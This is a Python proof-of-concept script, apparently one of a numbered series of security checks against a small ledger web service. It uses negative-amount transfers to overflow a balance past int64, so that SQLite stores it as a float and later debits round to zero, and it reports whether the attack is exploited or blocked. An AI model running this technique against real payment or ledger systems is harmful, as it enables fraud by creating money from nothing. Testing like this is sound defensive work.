#!/usr/bin/env python3
"""FLAW: nothing limits a balance, so negative amounts (see 02) can push one past 2**63,
where SQLite silently switches the value to REAL - after which small debits round away to
nothing and the source account can be spent from forever.

The race in 03 gets a balance there too, in about 13 rounds. This script only tries the
short way, so its BLOCKED means little while 03 still works."""
import math

from _common import banner, register, balance, transfer, verdict

banner("04 - A balance overflows int64 into REAL, destroying ledger precision",
       "no cap on a balance; SQLite coerces integer overflow to float, so small debits vanish")

attacker, atk_h = register("attacker")
sink, sink_h = register("sink")
mule, mule_h = register("mule")
start = balance(attacker, atk_h)

# Step 1: three negative-amount credits (see exploit 02) push the balance over 2**63.
print("\n  step 1: inflate the attacker balance past int64 using negative amounts")
mints = []
for i in range(3):
    r = transfer(attacker, sink, -(2 ** 62), atk_h)
    mints.append(r.status_code)
    print(f"    mint {i + 1}: HTTP {r.status_code}, balance = {balance(attacker, atk_h)!r}")

inflated = balance(attacker, atk_h)
is_float = isinstance(inflated, float)
print(f"\n  the balance is now stored as {type(inflated).__name__}: {inflated!r}")
if is_float:
    ulp = int(math.ulp(inflated))
    print(f"  floats this big are {ulp} apart - any debit under {ulp // 2} rounds to zero")

# Step 2: spend repeatedly with less than half that. The source is never actually debited.
ROUNDS, AMOUNT = 25, 1000
a0, v0 = balance(attacker, atk_h), balance(mule, mule_h)
print(f"\n  step 2: {ROUNDS} transfers of {AMOUNT} from account {attacker} -> {mule}")
for _ in range(ROUNDS):
    transfer(attacker, mule, AMOUNT, atk_h)
a1, v1 = balance(attacker, atk_h), balance(mule, mule_h)

print(f"\n  attacker account {attacker}: {a0!r} -> {a1!r}   debited: {a1 != a0}")
print(f"  mule     account {mule}: {v0} -> {v1}   gained {v1 - v0}")

refused = all(code in (400, 422) for code in mints) and inflated == start
verdict(
    exploited=is_float and a1 == a0 and v1 - v0 == ROUNDS * AMOUNT,
    blocked=refused and not is_float and a0 - a1 == v1 - v0 == start,
    how=f"{ROUNDS * AMOUNT} units created from nothing - the source balance never moved; "
        f"the ledger no longer conserves value",
    why=f"HTTP {mints[0]} on every mint, and the {v1 - v0} the mule gained is what the "
        f"attacker had",
)
